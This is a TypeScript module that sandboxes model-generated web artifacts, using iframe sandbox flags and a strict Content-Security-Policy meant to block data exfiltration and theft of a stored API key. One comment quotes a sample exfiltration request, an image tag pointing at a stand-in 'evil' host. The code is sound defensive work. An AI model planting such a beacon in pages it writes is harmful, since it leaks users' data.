// Containment for model-generated artifact code.
//
// Artifacts are written by a language model and are therefore untrusted input.
// Two mechanisms keep them contained, and they only work together:
//
//  1. `sandbox="allow-scripts"` WITHOUT `allow-same-origin`. Granting both is
//     self-defeating: the frame would run at Atlas's own origin and could read
//     `parent.localStorage`, which is where the user's OpenRouter key lives.
//     Omitting `allow-same-origin` puts the frame on an opaque origin, so the
//     parent DOM, its storage, and its cookies are all unreachable.
//  2. The CSP from `cspFor()`, which decides what the frame may load or reach.
//
// This module is pure (no React, no DOM) so the policy itself can be unit
// tested — the rules below are a security boundary, not styling.

/**
 * Artifact kinds the panel knows how to render.
 *
 * `document` and `slides` are prose, not programs: a report, a research sheet or
 * a deck, written in Markdown. They are deliberately NOT executable — there is
 * no reason to run model-authored script to show a document, and rendering them
 * with the app's own trusted Markdown renderer keeps raw HTML escaped rather
 * than merely sandboxed.
 */
export type ArtifactType =
  | "html"
  | "svg"
  | "markdown"
  | "code"
  | "mermaid"
  | "react"
  | "document"
  | "slides";

export interface Artifact {
  type: ArtifactType;
  lang: string;
  code: string;
  title: string;
  /**
   * False while the code is still arriving — a fenced block whose closing fence
   * has not appeared yet, which is the normal state mid-stream and the permanent
   * state when the provider truncated the response. The panel previews these
   * anyway; what it must not do is record one as a version the user can revert to.
   */
  complete?: boolean;
  /**
   * The file this artifact is, when the fence named one with `path="…"`.
   *
   * Relative and validated (see `validFencePath`). Absent for the single
   * unnamed artifact a conversation used to be limited to, which is what keeps
   * every existing conversation rendering exactly as before.
   */
  path?: string;
}

/** One file of what was built, with every version of it, oldest first. */
export interface ArtifactFile {
  path: string;
  versions: Artifact[];
}

/**
 * What the frame of a page may do.
 *
 * `allow-same-origin` is absent on purpose and must stay absent: with
 * `allow-scripts` it lets the frame reach out of the sandbox entirely. The
 * others are what an ordinary page needs. Without `allow-forms` the browser
 * does not even tell a page that its form was sent, so a to-do list with a form
 * did nothing at all; nothing can be sent anywhere, because of `form-action`.
 */
export const ARTIFACT_SANDBOX = "allow-scripts allow-forms allow-modals allow-popups allow-downloads allow-pointer-lock";

/** For the frame nobody sees, in which a page is tried out: no dialog and no download may come out of that. */
export const TRIAL_SANDBOX = "allow-scripts allow-forms";

/** What the frame of a page is trusted with beyond that. */
export const ARTIFACT_ALLOW = "fullscreen; clipboard-write; autoplay; gamepad; accelerometer; gyroscope";

/** Artifact types that execute code and therefore must render sandboxed. */
export function isExecutable(t: ArtifactType): boolean {
  return t === "html" || t === "svg" || t === "react";
}

/** Artifact types made of prose, rendered by the app's own Markdown renderer. */
export function isProse(t: ArtifactType): boolean {
  return t === "document" || t === "slides" || t === "markdown";
}

/**
 * Where a "Save as PDF" has to be driven from.
 *
 * Two paths, because the two kinds of artifact live in different documents.
 * An executable artifact is inside an opaque-origin iframe the parent cannot
 * reach into, so it has to print *itself* on request. A prose artifact is
 * rendered by the parent, so the parent builds a paginated document and prints
 * that. `null` means there is nothing worth paginating.
 */
export function printModeFor(t: ArtifactType): "frame" | "dom" | null {
  if (isExecutable(t)) return "frame";
  if (isProse(t) || t === "mermaid" || t === "code") return "dom";
  return null;
}

/**
 * Content-Security-Policy for an artifact document.
 *
 * `connect-src 'none'` is the anti-exfiltration rule: even a malicious artifact
 * has no channel to send anything out. `img-src` omits remote hosts for the same
 * reason — `<img src="https://evil/?data">` is a GET request. Remote scripts are
 * excluded too, which is what §1.4 (zero telemetry) requires; the React/Babel
 * runtime is served from Atlas's own origin instead (scripts/vendor-artifact-runtime.mjs).
 *
 * `'unsafe-eval'` costs nothing here: the frame runs whatever the page says
 * anyway, it has an origin of its own, and there is nothing to steal and nowhere
 * to send it. Vue's and Alpine's templates and Tone need it. A worker from a
 * `blob:` is under this same policy.
 *
 * `origin` must be an absolute origin. An opaque-origin document cannot resolve
 * `'self'` or a root-relative path back to Atlas.
 */
export function cspFor(origin: string): string {
  return [
    "default-src 'none'",
    `script-src 'unsafe-inline' 'unsafe-eval' ${origin}`,
    `style-src 'unsafe-inline' ${origin}`,
    `img-src data: blob: ${origin}`,
    `font-src data: ${origin}`,
    "media-src data: blob:",
    "connect-src 'none'",
    "form-action 'none'",
    "base-uri 'none'",
    "worker-src blob:",
    "frame-src 'none'",
    "object-src 'none'",
  ].join("; ");
}

/**
 * A page with its policy, and with what goes before anything of its own.
 *
 * The policy only governs what comes after it and only counts in the head. So
 * it is not put into the head the page writes, which can be missing, stand in a
 * comment or be a `<header>`: it comes first in the document, where the browser
 * opens a head for it, and what the page says about its own is added to that.
 */
export function withCsp(html: string, origin: string, head = ""): string {
  const page = html.replace(/^\s*(?:<\?xml[^>]*\?>\s*)?<!doctype[^>]*>/i, "");
  return `<!DOCTYPE html><meta http-equiv="Content-Security-Policy" content="${cspFor(origin)}">${head}${page}`;
}
